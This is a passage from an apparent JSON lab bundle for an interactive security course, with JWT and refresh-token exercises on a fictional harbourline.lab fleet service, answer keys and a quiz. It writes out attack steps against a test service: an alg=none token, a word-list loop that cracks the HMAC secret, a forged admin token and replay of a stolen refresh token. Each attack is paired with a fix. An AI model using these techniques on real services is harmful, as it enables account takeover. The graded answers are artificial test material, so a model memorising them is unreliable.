<code>JWT_REQUIRE_EXP</code>.","<code>JWT_REQUIRE_EXP = True</code>, then restart, then the token of Jason again.","The answer is: claim exp is missing."],learnHtml:"The service checks the end only if there is one. That is half a check. Turn it round: no end, no entry.",answer:{cmds:["sudo sed -i 's/^JWT_REQUIRE_EXP.*/JWT_REQUIRE_EXP = True/' /srv/fleet/settings.py","sudo systemctl restart fleet",'curl -s -H "Authorization: Bearer $(cat jason-token.txt)" https://fleet.harbourline.lab/me']},titleHtml:"Close it: tokens without <code>exp</code> must be refused. Prove it with the token of Jason"},{id:"canteen",title:"Third mistake. Mary is the admin of the canteen. Get her token from `https://canteen.harbourline.lab/login`, and open `/admin/users` of the **fleet** with it",type:"simulated_state",condition:"has(/var/log/fleet/app.log, /event=admin-list sub=mary token=menu-1/)",see:{t:"A token for somebody else",id:"s-a-token-for-somebody-else"},near:[{k:"if",cond:"handLike(/^POST \\/login [\\s\\S]*host",html:"?canteen[\\s\\S]*=&gt;\\nHTTP/\\S+ 200/i): You have the token of the canteen. Now send it to the <strong>fleet</strong>, to <code>/admin/users</code>."},{k:"prog",name:"curl"}],hints:["The canteen has the same sign-in: <code>/login</code>, with the same JSON.","<code>C=$(curl -s --json &#39;{&quot;user&quot;:&quot;mary&quot;,&quot;password&quot;:&quot;Lantern-Quay-7&quot;}&#39; https://canteen.harbourline.lab/login | grep access_token | cut -d&#39;&quot;&#39; -f4)</code>","<code>curl -H &quot;Authorization: Bearer $C&quot; https://fleet.harbourline.lab/admin/users</code>"],learnHtml:"This token is not forged. It is new, it has an end, and the signature is genuine. It only comes from another door. In the canteen, Mary may change the menu. See what she may do with the ships.",answer:{cmds:[`C=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://canteen.harbourline.lab/login | grep access_token | cut -d'"' -f4)`,'curl -s -H "Authorization: Bearer $C" https://fleet.harbourline.lab/admin/users']},titleHtml:"Third mistake. Mary is the admin of the canteen. Get her token from <code>https://canteen.harbourline.lab/login</code>, and open <code>/admin/users</code> of the <strong>fleet</strong> with it"},{id:"audfix",title:"Close it: the fleet accepts only tokens that are meant for `fleet`. Prove it with the token of the canteen",type:"simulated_state",condition:"setting(fleet, JWT_AUDIENCE == fleet) && handLike(/wrong audience/)",see:{t:"A token for somebody else",id:"s-a-token-for-somebody-else"},near:[{k:"if",cond:"setting(fleet, JWT_AUDIENCE == fleet)",html:"The setting is active. Now test it with the token of the canteen."},{k:"if",cond:"has(/srv/fleet/settings.py, /^JWT_AUDIENCE\\s*=\\s*fleet/m)",html:"The word needs quotes: <code>&quot;fleet&quot;</code>."},{k:"prog",name:"systemctl"}],hints:["The line is <code>JWT_AUDIENCE</code>. Now it says <code>None</code>: not checked.","<code>JWT_AUDIENCE = &quot;fleet&quot;</code>, then restart, then the token of the canteen again.","The answer is: wrong audience."],learnHtml:"The token says honestly for whom it is meant. The fleet only has to read it. Decode it once more, and look at <code>aud</code>. Then tell the fleet its own name.",answer:{cmds:[`sudo sed -i 's/^JWT_AUDIENCE = None/JWT_AUDIENCE = "fleet"/' /srv/fleet/settings.py`,"sudo systemctl restart fleet",'curl -s -H "Authorization: Bearer $C" https://fleet.harbourline.lab/admin/users']},titleHtml:"Close it: the fleet accepts only tokens that are meant for <code>fleet</code>. Prove it with the token of the canteen"},{id:"weak",title:"Fourth mistake. Get a normal token of Mary, and try the words of `~/common-words.txt` as the secret. Which one fits?",type:"answer_submitted",prompt:"Secret",accept:["anchor"],see:{t:"A secret from a word list",id:"s-a-secret-from-a-word-list"},near:[{k:"cmd",re:"for w in",fl:"",html:"Does the loop print nothing? Then <code>$T</code> is not a real token of the fleet. Sign in as mary once more."},{k:"ans",v:"harbour",html:"Near the water, but not right. Let the loop find it."},{k:"ans",v:"secret",html:"Many people use this one! Not here. Let the loop find it."}],hints:["First a real token of Mary: <code>T=$(curl -s --json &#39;{&quot;user&quot;:&quot;mary&quot;,&quot;password&quot;:&quot;Lantern-Quay-7&quot;}&#39; https://fleet.harbourline.lab/login | grep access_token | cut -d&#39;&quot;&#39; -f4)</code>","<code>jwt decode --secret WORD $T</code> succeeds only with the right word. The lesson has a loop for the whole list.","The secret is <strong>anchor</strong>. You could also read it in the settings, but an attacker cannot."],learnHtml:"Three doors are closed. The last one is the worst, because nobody can see that you are working on it. You need one normal token, a list of words, and a second of time. The server hears nothing.",answer:{v:"anchor"},titleHtml:"Fourth mistake. Get a normal token of Mary, and try the words of <code>~/common-words.txt</code> as the secret. Which one fits?"},{id:"forge",title:"Now you can sign. Make a good-looking token with the role `admin`, and open `/admin/users`. All your repairs do not help",type:"simulated_state",condition:"sinceRawLike(audfix, /^GET \\/admin\\/users [\\s\\S]*=>\\nHTTP\\/\\S+ 200/)",see:{t:"A secret from a word list",id:"s-a-secret-from-a-word-list"},near:[{k:"if",cond:"sinceRawLike(audfix, /wrong audience|claim aud is missing/)",html:"The token needs the right audience: <code>-a fleet</code>."},{k:"if",cond:"sinceRawLike(audfix, /claim exp is missing/)",html:"The token needs an end: <code>-e=+15m</code>."},{k:"prog",name:"jwt"}],hints:["<code>jwt encode --secret anchor</code>, with <code>-P sub=mary -P role=admin</code>, <code>-a fleet</code> and <code>-e=+15m</code>.","<code>F=$(jwt encode --secret anchor -P sub=mary -P role=admin -a fleet -e=+15m)</code>","<code>curl -H &quot;Authorization: Bearer $F&quot; https://fleet.harbourline.lab/admin/users</code>"],learnHtml:"Now every check is on, and none of them helps. Your token has a good method, an end, the right audience and a genuine signature. The service cannot know that it did not make it.",answer:{cmds:["F=$(jwt encode --secret anchor -P sub=mary -P role=admin -a fleet -e=+15m)",'curl -s -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users']},titleHtml:"Now you can sign. Make a good-looking token with the role <code>admin</code>, and open <code>/admin/users</code>. All your repairs do not help"},{id:"secretfix",title:"Close it: put a **random** secret of 32 bytes into the settings, and restart. `openssl rand -hex 32` makes one",type:"simulated_state",condition:"strongset(fleet, JWT_SECRET, 256)",see:{t:"A secret from a word list",id:"s-a-secret-from-a-word-list"},near:[{k:"cmd",re:"sed -i 's.*\\$N",fl:"",html:"In single quotes, bash does not replace <code>$N</code>. Use double quotes around the sed command."},{k:"if",cond:'has(/srv/fleet/settings.py, /^JWT_SECRET\\s*=\\s*"([0-9a-f]{64,}|[\\w+\\/-]{43,}=?)"/m)',html:"The new secret is in the file. Restart the service."},{k:"if",cond:'has(/srv/fleet/settings.py, /^JWT_SECRET\\s*=\\s*"(?!anchor")[^"]*"/m)',html:"This secret is too short. 32 random bytes are 64 signs in hex: <code>openssl rand -hex 32</code>."}],hints:["<code>openssl rand -hex 32</code> prints one. Copy it into the line <code>JWT_SECRET</code>, between the quotes.","Or let the shell do it: <code>N=$(openssl rand -hex 32)</code>, then <code>sudo sed -i &quot;s/^JWT_SECRET.*/JWT_SECRET = \\&quot;$N\\&quot;/&quot; /srv/fleet/settings.py</code>","Then <code>sudo systemctl restart fleet</code>."],learnHtml:"A secret for a machine does not have to be nice for people. Nobody has to remember it. So take 32 random bytes, written as 64 hex signs.",answer:{cmds:["N=$(openssl rand -hex 32)",'sudo sed -i "s/^JWT_SECRET.*/JWT_SECRET = \\"$N\\"/" /srv/fleet/settings.py',"sudo systemctl restart fleet"]},titleHtml:"Close it: put a <strong>random</strong> secret of 32 bytes into the settings, and restart. <code>openssl rand -hex 32</code> makes one"},{id:"dead",title:"Send your forged token once more. The new secret has made all old tokens worthless, the good ones, too",type:"simulated_state",condition:"sinceRawLike(secretfix, /^GET \\/admin\\/users [\\s\\S]*=>\\n[\\s\\S]*signature verification failed/)",see:{t:"A secret from a word list",id:"s-a-secret-from-a-word-list"},near:[{k:"if",cond:"handLike(/^GET \\/admin\\/users [\\s\\S]*token has expired/)",html:"Your forged token is too old already. Any token that was signed with <code>anchor</code> will do: make a new one with <code>jwt encode</code>."},{k:"prog",name:"curl"}],hints:["The same command as before, with <code>$F</code>.","<code>curl -H &quot;Authorization: Bearer $F&quot; https://fleet.harbourline.lab/admin/users</code>"],learnHtml:"See what the change does to the tokens that are already out there. Yours is only a few minutes old and not expired, but it was signed with the old word. The tokens of all honest users have the same fate.",answer:{cmds:['curl -s -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users']},titleHtml:"Send your forged token once more. The new secret has made all old tokens worthless, the good ones, too"},{id:"url",title:"One more leak. A script wrote a whole token into the address, and so it stands in `/var/log/nginx/fleet.access.log`. Decode it: whose token was it?",type:"answer_submitted",prompt:"User",accept:["paige","paige riley"],see:{t:"Tokens in the wrong place",id:"s-tokens-in-the-wrong-place"},near:[{k:"ans",v:"admin",html:"This is the role. Whose name stands at <code>sub</code>?"},{k:"ans",v:"jason",html:"That was the old one from the ticket. Decode the token from the access log."}],hints:["<code>grep token= /var/log/nginx/fleet.access.log</code>","Copy the token, everything behind <code>token=</code> up to the next space, and decode it with <code>jwt decode</code>.","<code>jwt decode $(grep -o &#39;token=[^ ]*&#39; /var/log/nginx/fleet.access.log | cut -d= -f2)</code>. The subject is <strong>paige</strong>, an admin."],learnHtml:"The settings are good now. But tokens can still be lost by carelessness. A report script used the address instead of the header, and web servers write down every address. This token was valid for three months.",answer:{v:"paige"},titleHtml:"One more leak. A script wrote a whole token into the address, and so it stands in <code>/var/log/nginx/fleet.access.log</code>. Decode it: whose token was it?"}],flags:[],quiz:[{id:"q1",prompt:"A library reads `alg` in the header of the token, and then checks with this method. Why is this dangerous?",options:["The header is encrypted","The header is too short","The method has to be the newest one","The header is written by whoever made the token"],correct:3,explanation:"The attacker chooses the check, for example none. The service must have its own fixed list of allowed methods, and ignore everything else.",promptHtml:"A library reads <code>alg</code> in the header of the token, and then checks with this method. Why is this dangerous?",optionsHtml:["The header is encrypted","The header is too short","The method has to be the newest one","The header is written by whoever made the token"],explHtml:"The attacker chooses the check, for example none. The service must have its own fixed list of allowed methods, and ignore everything else."},{id:"q2",prompt:"Somebody tries a million secrets against your token. What do you see in your log?",options:["One warning for each thousand tries","A slow server","Nothing","A million failed sign-ins"],correct:2,explanation:"He needs only one token. He calculates the signatures on his own computer, and compares. Only a secret with enough random bits helps.",promptHtml:"Somebody tries a million secrets against your token. What do you see in your log?",optionsHtml:["One warning for each thousand tries","A slow server","Nothing","A million failed sign-ins"],explHtml:"He needs only one token. He calculates the signatures on his own computer, and compares. Only a secret with enough random bits helps."},{id:"q3",prompt:"Which secret is good for HS256?",options:["32 bytes from a random generator","A sentence that you can remember","The name of the company with a year behind it","The same secret as in the example of the library"],correct:0,explanation:"RFC 7518 asks for a key at least as long as the hash, 256 bits. RFC 8725 says: no passwords that people can remember.",promptHtml:"Which secret is good for HS256?",optionsHtml:["32 bytes from a random generator","A sentence that you can remember","The name of the company with a year behind it","The same secret as in the example of the library"],explHtml:"RFC 7518 asks for a key at least as long as the hash, 256 bits. RFC 8725 says: no passwords that people can remember."},{id:"q4",prompt:"What does the check of `aud` prevent?",options:["That a token is used after its end","That a token for one service opens another one","That somebody reads the token","That two users have the same name"],correct:1,explanation:"The signature of the canteen token is genuine. But the token was never meant for the ships. Only the audience says so.",promptHtml:"What does the check of <code>aud</code> prevent?",optionsHtml:["That a token is used after its end","That a token for one service opens another one","That somebody reads the token","That two users have the same name"],explHtml:"The signature of the canteen token is genuine. But the token was never meant for the ships. Only the audience says so."},{id:"q5",prompt:"The secret has leaked. You change it, and restart. What do the users notice?",options:["Nothing at all","Only the admins are signed out","They all have to sign in again","Their passwords are gone"],correct:2,explanation:"Every old token has a signature that does not fit any more. That is unpleasant, but exactly what you want in this moment.",promptHtml:"The secret has leaked. You change it, and restart. What do the users notice?",optionsHtml:["Nothing at all","Only the admins are signed out","They all have to sign in again","Their passwords are gone"],explHtml:"Every old token has a signature that does not fit any more. That is unpleasant, but exactly what you want in this moment."}],groups:[{title:"The trace, and the first mistake",checks:["notice","none","algfix"]},{title:"Too old, and for somebody else",checks:["eternal","expfix","canteen","audfix"]},{title:"The secret",checks:["weak","forge","secretfix","dead"]},{title:"One more leak",checks:["url"]}],walk:`<ol>
<li><code>grep admin-list /var/log/fleet/app.log</code></li>
<li>Token Lens, <code>Encode</code>: algorithm <code>none</code>, payload <code>{&quot;sub&quot;:&quot;mary&quot;,&quot;role&quot;:&quot;admin&quot;}</code>. <code>Type T=... in the terminal</code>. Then <code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/admin/users</code></li>
<li><code>JWT_ALGORITHMS = [&quot;HS256&quot;]</code>, <code>sudo systemctl restart fleet</code>, the same curl command.</li>
<li><code>curl -H &quot;Authorization: Bearer $(cat jason-token.txt)&quot; https://fleet.harbourline.lab/me</code></li>
<li><code>JWT_REQUIRE_EXP = True</code>, restart, the same command.</li>
<li><code>C=$(curl -s --json &#39;{&quot;user&quot;:&quot;mary&quot;,&quot;password&quot;:&quot;Lantern-Quay-7&quot;}&#39; https://canteen.harbourline.lab/login | grep access_token | cut -d&#39;&quot;&#39; -f4)</code>, then <code>/admin/users</code> with <code>$C</code>.</li>
<li><code>JWT_AUDIENCE = &quot;fleet&quot;</code>, restart, the same command.</li>
<li>Get a token of Mary from the fleet, then the loop from above.</li>
<li><code>F=$(jwt encode --secret anchor -P sub=mary -P role=admin -a fleet -e=+15m)</code>, then <code>/admin/users</code> with <code>$F</code>.</li>
<li><code>openssl rand -hex 32</code>, copy it into <code>JWT_SECRET</code>, restart.</li>
<li><code>/admin/users</code> with <code>$F</code> again.</li>
<li><code>grep token= /var/log/nginx/fleet.access.log</code>, then <code>jwt decode</code> with the token.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Which checks a service must make before it believes a token</li>
<li>Why <code>none</code>, weak secrets, missing ends and a missing audience are dangerous</li>
<li>How to test your own service for these mistakes</li>
<li>What you can see in the logs, and what you cannot</li>
</ul>
<p>You try everything here on our own test service, with permission. Never test the tokens of somebody else&#39;s service without a written yes.</p>
<h2 id="s-what-a-careful-service-checks">What a careful service checks</h2>
<p>A token is a letter from the outside. Before the service believes one word of it, it has to answer six questions. <strong>RFC 8725</strong>, the collection of best practices for JWT, is about exactly these.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Setting in <code>/srv/fleet/settings.py</code></th>
<th>Good value</th>
</tr>
</thead>
<tbody><tr>
<td>Is the signature checked at all?</td>
<td><code>JWT_VERIFY_SIGNATURE</code></td>
<td><code>True</code></td>
</tr>
<tr>
<td>With a method that <strong>we</strong> allow?</td>
<td><code>JWT_ALGORITHMS</code></td>
<td><code>[&quot;HS256&quot;]</code></td>
</tr>
<tr>
<td>With a secret that nobody can guess?</td>
<td><code>JWT_SECRET</code></td>
<td>32 random bytes</td>
</tr>
<tr>
<td>Is it still valid?</td>
<td><code>JWT_REQUIRE_EXP</code></td>
<td><code>True</code></td>
</tr>
<tr>
<td>Is it meant for us?</td>
<td><code>JWT_AUDIENCE</code></td>
<td><code>&quot;fleet&quot;</code></td>
</tr>
<tr>
<td>Is it from somebody whom we trust?</td>
<td>The claim <code>iss</code></td>
<td>A fixed list</td>
</tr>
</tbody></table></div>
<p>After each change: <code>sudo systemctl restart fleet</code>. If the service does not start again, <code>journalctl -u fleet -n 20</code> shows the line with the mistake.</p>
<h2 id="s-the-algorithm-none">The algorithm none</h2>
<p>The standard knows a method that is no method: <code>&quot;alg&quot;:&quot;none&quot;</code>. Such a token has no signature. Behind the second dot, there is nothing.</p>
<pre><code>eyJhbGciOiJub25lIn0.eyJzdWIiOiJtYXJ5Iiwicm9sZSI6ImFkbWluIn0.
</code></pre>
<p>The Token Lens reads such a token. <code>jwt decode</code> refuses it, because this program does not know the method <code>none</code>.</p>
<p>It was meant for systems that protect the token in another way. In 2015, a researcher, Tim McLean, showed that several libraries accepted such tokens, although a secret was set. They read the method out of the token, and did what it said. So the attacker decides how he is checked.</p>
<p>A cousin of this mistake: a service uses <code>RS256</code> with two keys. The attacker writes <code>HS256</code> into the header, and signs with the <strong>public</strong> key, which everybody knows. A careless library uses it as the secret.</p>
<p>The cure is the same for both. The service has a list of allowed methods, and never looks at the header to choose one.</p>
<p>There is an even simpler mistake: the program only <strong>decodes</strong> the token, and forgets to check it. Many libraries have two functions with similar names, <code>decode</code> and <code>verify</code>. Use the second one.</p>
<h2 id="s-a-secret-from-a-word-list">A secret from a word list</h2>
<p>Whoever has one valid token can try secrets <strong>on his own computer</strong>. He calculates the signature with each word, and compares. The server gets no request, so there is no log and no limit. Good programs try many millions of words in a second.</p>
<pre><code>for w in $(cat common-words.txt); do jwt decode --secret $w $T &gt;/dev/null 2&gt;&amp;1 &amp;&amp; echo $w; done
</code></pre>
<p>With 25 words, this takes a second. If the secret is a word, a name with a year, or the example from the manual of the library, it falls. A random secret with 256 bits does not.</p>
<pre><code>openssl rand -hex 32
</code></pre>
<p>The secret belongs into a file that only the service can read, or into a store for secrets. Never into the source code, and never into Git. If it has leaked: make a new one at once. All tokens become invalid, and everybody signs in again.</p>
<h2 id="s-a-token-without-an-end">A token without an end</h2>
<p>A token with a good signature and without <code>exp</code> is valid for ever. It does not help that the user has left the company, or has a new password. Such tokens turn up in old tickets, in scripts and in backups.</p>
<p>So the service must <strong>demand</strong> <code>exp</code>, and not only check it if it is there. And the time between birth and end should be short: minutes for an access token, not months.</p>
<h2 id="s-a-token-for-somebody-else">A token for somebody else</h2>
<p>A company often has one place for the secrets, and ten services. Mary is the admin of the canteen. Her canteen token says <code>&quot;role&quot;:&quot;admin&quot;</code>, and the signature is genuine. If the fleet does not look at <code>aud</code>, she is an admin there as well.</p>
<p>The token says itself for whom it is: <code>&quot;aud&quot;:&quot;canteen&quot;</code>. The service only has to read it. It is even better if every service has its own key.</p>
<h2 id="s-tokens-in-the-wrong-place">Tokens in the wrong place</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Place</th>
<th>Why it is bad</th>
</tr>
</thead>
<tbody><tr>
<td>The address, <code>?token=...</code></td>
<td>It stands in the log of the server, in the history, and perhaps in the <code>Referer</code></td>
</tr>
<tr>
<td>The logs of the program</td>
<td>Everybody who may read logs can use it</td>
</tr>
<tr>
<td><code>localStorage</code></td>
<td>Every script on the page can read it, see the lab &quot;Web storage&quot;</td>
</tr>
<tr>
<td>Secrets inside the claims</td>
<td>Everybody can decode them</td>
</tr>
</tbody></table></div>
<p>If a log needs a trace of the token, write its <code>jti</code> or a hash of it.</p>
<h2 id="s-what-the-log-shows">What the log shows</h2>
<p>The fleet writes down each use of the admin list, with the number of the token:</p>
<pre><code>2026-11-18 08:06:47 INFO event=admin-list sub=paige token=9d31c6b8-55 ip=10.20.4.52
2026-11-17 23:52:27 INFO event=admin-list sub=jason token=- ip=203.0.113.77
</code></pre>
<p>The second line is wrong in three ways: Jason is no admin, the token has no number, and the address is not ours. A rule that compares the role in the token with the role in the database would have rung a bell.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.rfc-editor.org/rfc/rfc8725.html" target="_blank" rel="noopener noreferrer">RFC 8725, JSON Web Token Best Current Practices</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">JSON Web Token Cheat Sheet, OWASP</a></li>
<li><a href="https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/" target="_blank" rel="noopener noreferrer">Tim McLean: critical vulnerabilities in JWT libraries, 2015</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"11-refresh-tokens",title:"Access and refresh tokens",summary:"A token should die young, but nobody wants to sign in every quarter of an hour. So there are two of them. Use the pair, steal the long one, let the server notice the theft, and find out why a sign-out is not so easy with tokens.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["jwt","refresh token","access token","rotation","revocation","logout","curl"],objectives:["Explain why there are two kinds of tokens","Get a new access token with a refresh token","Set up rotation and the detection of reuse","Say what a sign-out can and cannot do with JWT"],standards:{rfc:["RFC 9700","RFC 7009","RFC 6749"],cwe:["CWE-613","CWE-294"],owasp:["A07:2025"],mitre_attack:["T1550.001"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"fleet01",ip:"10.20.4.64"},kits:["web","cookies"],apps:["terminal","tokens","tide","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Martin: signed out, and still inside",body:"The app on the bridge of the Tern asks for my password every 15 minutes. Tyler has built something against that, with a second token. Now I can sign out, and the app still shows the ships! Please look at it. You are on fleet01, the sudo password is shellschool. For tests: mary, Lantern-Quay-7.",icon:"tokens"},web:{sites:[{use:"fleet",settings:{REFRESH_TOKENS:!0,REFRESH_ROTATE:!1,REFRESH_REUSE_ENDS_ALL:!1},show:["ACCESS_TOKEN_SECONDS","REFRESH_TOKENS","REFRESH_TOKEN_SECONDS","REFRESH_ROTATE","REFRESH_REUSE_ENDS_ALL","CHECK_REVOKED"]}]}},checks:[{id:"two",title:"Sign in: `curl -d 'user=mary&password=Lantern-Quay-7' https://fleet.harbourline.lab/login`. Beside the access token comes a second one. What is its name in the answer?",type:"answer_submitted",prompt:"Name",accept:["refresh_token","refresh token"],see:{t:"Two tokens",id:"s-two-tokens"},near:[{k:"ans",v:"access_token",html:"You know this one from the last labs. There is another one below it."},{k:"ans",v:"token_type",html:"This says only how the token is sent. Look for another token."}],hints:["Run the command from the task.","The answer has four fields. Two of them are tokens.","The second one is called <strong>refresh_token</strong>."],learnHtml:"The sign-in looks as before, but the answer is longer. Read the names on the left side. One token you know already. The other one is the answer to Martin&#39;s wish to type his password only once.",answer:{v:"refresh_token"},titleHtml:"Sign in: <code>curl -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; https://fleet.harbourline.lab/login</code>. Beside the access token comes a second one. What is its name in the answer?"},{id:"begin",title:"Try `jwt decode` with the second token. It does not work, because it is an **opaque** text. With which three signs do all of them begin?",type:"answer_submitted",prompt:"Three signs",accept:["rt_"],see:{t:"Two tokens",id:"s-two-tokens"},near:[{k:"ans",v:"eyJ",html:"That is the access token. Look at the refresh token."}],hints:["Store the answer in variables. The three lines stand in the lesson, under &quot;Two tokens&quot;.","<code>jwt decode $R</code> says: The JWT provided is invalid. It has no three parts. <code>echo $R</code> shows it.","It begins with <strong>rt_</strong>."],learnHtml:"You can take the access token apart. The other one has nothing inside. It is a random text, and only the server knows what it stands for. Exactly like a session id.",answer:{v:"rt_"},titleHtml:"Try <code>jwt decode</code> with the second token. It does not work, because it is an <strong>opaque</strong> text. With which three signs do all of them begin?"},{id:"days",title:"Look into `/srv/fleet/settings.py`. How many **days** does the second token live?",type:"answer_submitted",prompt:"Days",accept:["14","14 days","fourteen"],see:{t:"Two tokens",id:"s-two-tokens"},near:[{k:"ans",v:"1209600",html:"These are the seconds. The setting shows you the days, too."},{k:"ans",v:"15",html:"These are the minutes of the access token."}],hints:["<code>grep REFRESH /srv/fleet/settings.py</code>","<code>14 * 86400</code>. A day has 86400 seconds.","So it lives <strong>14</strong> days."],learnHtml:"Such a token must live long, otherwise it would be useless. How long, stands in the settings of the service. The number is written as a calculation, so that people can read it.",answer:{v:"14"},titleHtml:"Look into <code>/srv/fleet/settings.py</code>. How many <strong>days</strong> does the second token live?"},{id:"renew",title:"Move the clock with `labclock +20m`, so that the access token is too old. Then get a new one at `/token/refresh`, and ask for `/ships` with it",type:"simulated_state",condition:"labclock >= 900 && handLike(/^POST \\/token\\/refresh [\\s\\S]*=>\\nHTTP\\/\\S+ 200/) && handLike(/^GET \\/ships [\\s\\S]*=>\\nHTTP\\/\\S+ 200/)",see:{t:"Two tokens",id:"s-two-tokens"},near:[{k:"cmd",re:"-d '[^']*\\$R",fl:"",html:"In single quotes, bash does not replace <code>$R</code>. Use double quotes."},{k:"if",cond:"handLike(/^POST \\/token\\/refresh [\\s\\S]*unknown refresh token/)",html:"The server does not know this token. Look at it with <code>echo $R</code>. It must begin with <code>rt_</code>."},{k:"if",cond:"handLike(/^POST \\/token\\/refresh [\\s\\S]*=>\\nHTTP\\/\\S+ 200/)",html:"You have a new access token. Take it out of the answer, and use it for <code>/ships</code>."},{k:"prog",name:"curl"}],hints:["<code>labclock +20m</code>, and then the refresh: <code>curl -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/token/refresh</code>. Double quotes, so that bash replaces <code>$R</code>.","Store the answer, and take the new access token out of it, as at the sign-in.","Then <code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/ships</code>"],learnHtml:"Now the normal life of an app. The access token has expired, the service says 401. The app does not ask you. It shows the refresh token, gets a new access token, and tries again.",answer:{cmds:["A=$(curl -s -d 'user=mary&password=Lantern-Quay-7' https://fleet.harbourline.lab/login)",`R=$(echo "$A" | grep refresh_token | cut -d'"' -f4)`,"labclock +20m",'A=$(curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/token/refresh)',`T=$(echo "$A" | grep access_token | cut -d'"' -f4)`,'curl -s -H "Authorization: Bearer $T" https://fleet.harbourline.lab/ships']},titleHtml:"Move the clock with <code>labclock +20m</code>, so that the access token is too old. Then get a new one at <code>/token/refresh</code>, and ask for <code>/ships</code> with it"},{id:"again",title:"Be a thief who has copied the refresh token of Mary. Send the **same** one to `/token/refresh` again. It works once more, and it would work for 14 days",type:"simulated_state",condition:"rtused(200)",see:{t:"Rotation",id:"s-rotation"},near:[{k:"if",cond:"handLike(/^POST \\/token\\/refresh [\\s\\S]*=>\\nHTTP\\/\\S+ 200/)",html:"That worked. Now the same command again, with the same <code>$R</code>."},{k:"prog",name:"curl"}],hints:["Send exactly the same <code>$R</code> as before.","<code>curl -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/token/refresh</code>","Repeat it as often as you like. It always works."],learnHtml:"The app has used the refresh token, and still has it. So a copy still works. Imagine that somebody has read it from the backup of a phone. Nobody would ever notice.",answer:{cmds:['curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/token/refresh']},titleHtml:"Be a thief who has copied the refresh token of Mary. Send the <strong>same</strong> one to <code>/token/refresh</code> again. It works once more, and it would work for 14 days"},{id:"rotate",title:"First defence, rotation: each refresh token works only once, and brings a new one. Set `REFRESH_ROTATE` to `True`, restart `fleet`, sign in, and use one refresh token twice",type:"simulated_state",condition:"setting(fleet, REFRESH_ROTATE == True) && rtused(400)",see:{t:"Rotation",id:"s-rotation"},near:[{k:"if",cond:"setting(fleet, REFRESH_ROTATE == True)",html:"The setting is active. Sign in, and then use one refresh token two times."},{k:"if",cond:"has(/srv/fleet/settings.py, /^REFRESH_ROTATE\\s*=\\s*True/m)",html:"The file is right. Restart the service."},{k:"prog",name:"systemctl"}],hints:["<code>REFRESH_ROTATE = True</code>, then <code>sudo systemctl restart fleet</code>.","Sign in again and store <code>$R</code>. Then use the same <code>$R</code> two times.","The first time you get a pair. The second time: refresh token was already used."],learnHtml:"A ticket that works only once is much harder to steal. Each refresh brings two new tokens, and the old refresh token is dead. The app must remember the new one each time.",answer:{cmds:["sudo sed -i 's/^REFRESH_ROTATE.*/REFRESH_ROTATE = True/' /srv/fleet/settings.py","sudo systemctl restart fleet","A=$(curl -s -d 'user=mary&password=Lantern-Quay-7' https://fleet.harbourline.lab/login)",`R=$(echo "$A" | grep refresh_token | cut -d'"' -f4)`,'curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/token/refresh','curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/token/refresh']},titleHtml:"First defence, rotation: each refresh token works only once, and brings a new one. Set <code>REFRESH_ROTATE</code> to <code>True</code>, restart <code>fleet</code>, sign in, and use one refresh token twice"},{id:"reuse",title:"Second defence: if an old refresh token comes back, two people have it. Set `REFRESH_REUSE_ENDS_ALL` to `True`, and play it: the thief is faster, then Mary uses her old token, and then even the **new** token of the thief is dead",type:"simulated_state",condition:"has(/var/log/fleet/app.log, /event=reuse-detected/) && rawLike(/this sign-in was ended/)",see:{t:"Rotation",id:"s-rotation"},near:[{k:"if",cond:"has(/var/log/fleet/app.log, /event=reuse-detected/)",html:"The server has noticed it. Now try the <strong>new</strong> token, the one that the thief got."},{k:"if",cond:"setting(fleet, REFRESH_REUSE_ENDS_ALL == True)",html:"The setting is active. Sign in, use the token once, and then use the same one again."},{k:"prog",name:"systemctl"}],hints:["<code>REFRESH_REUSE_ENDS_ALL = True</code>, restart, sign in as Mary, and store her token in <code>$R</code>.","The thief is faster: <code>B=$(curl -s -d &quot;refresh_token=$R&quot; https://fleet.harbourline.lab/token/refresh)</code>, and <code>R2=$(echo &quot;$B&quot; | grep refresh_token | cut -d&#39;&quot;&#39; -f4)</code>. Then Mary uses <code>$R</code>.","Then the thief tries his new token: <code>curl -d &quot;refresh_token=$R2&quot; https://fleet.harbourline.lab/token/refresh</code>. The answer: this sign-in was ended."],learnHtml:"Now the clever part. If a used token comes back, something is wrong: somebody has a copy. The server ends the whole sign-in, with all tokens that came from it. Play both people, one after the other.",answer:{cmds:["sudo sed -i 's/^REFRESH_REUSE_ENDS_ALL.*/REFRESH_REUSE_ENDS_ALL = True/' /srv/fleet/settings.py","sudo systemctl restart fleet","A=$(curl -s -d 'user=mary&password=Lantern-Quay-7' https://fleet.harbourline.lab/login)",`R=$(echo "$A" | grep refresh_token | cut -d'"' -f4)`,'B=$(curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/token/refresh)',`R2=$(echo "$B" | grep refresh_token | cut -d'"' -f4)`,'curl -s -d "refresh_token=$R" https://fleet.harbourline.lab/token/refresh','curl -s -d "refresh_token=$R2" https://fleet.harbourline.lab/token/refresh']},titleHtml:"Second defence: if an old refresh token comes back, two people have it. Set <code>REFRESH_REUSE_ENDS_ALL</code> to <code>True</code>, and play it: the thief is faster, then Mary uses her old token, and then even the <strong>new</strong> token of the thief is dead"},{id:"wrong",title:"What happens if 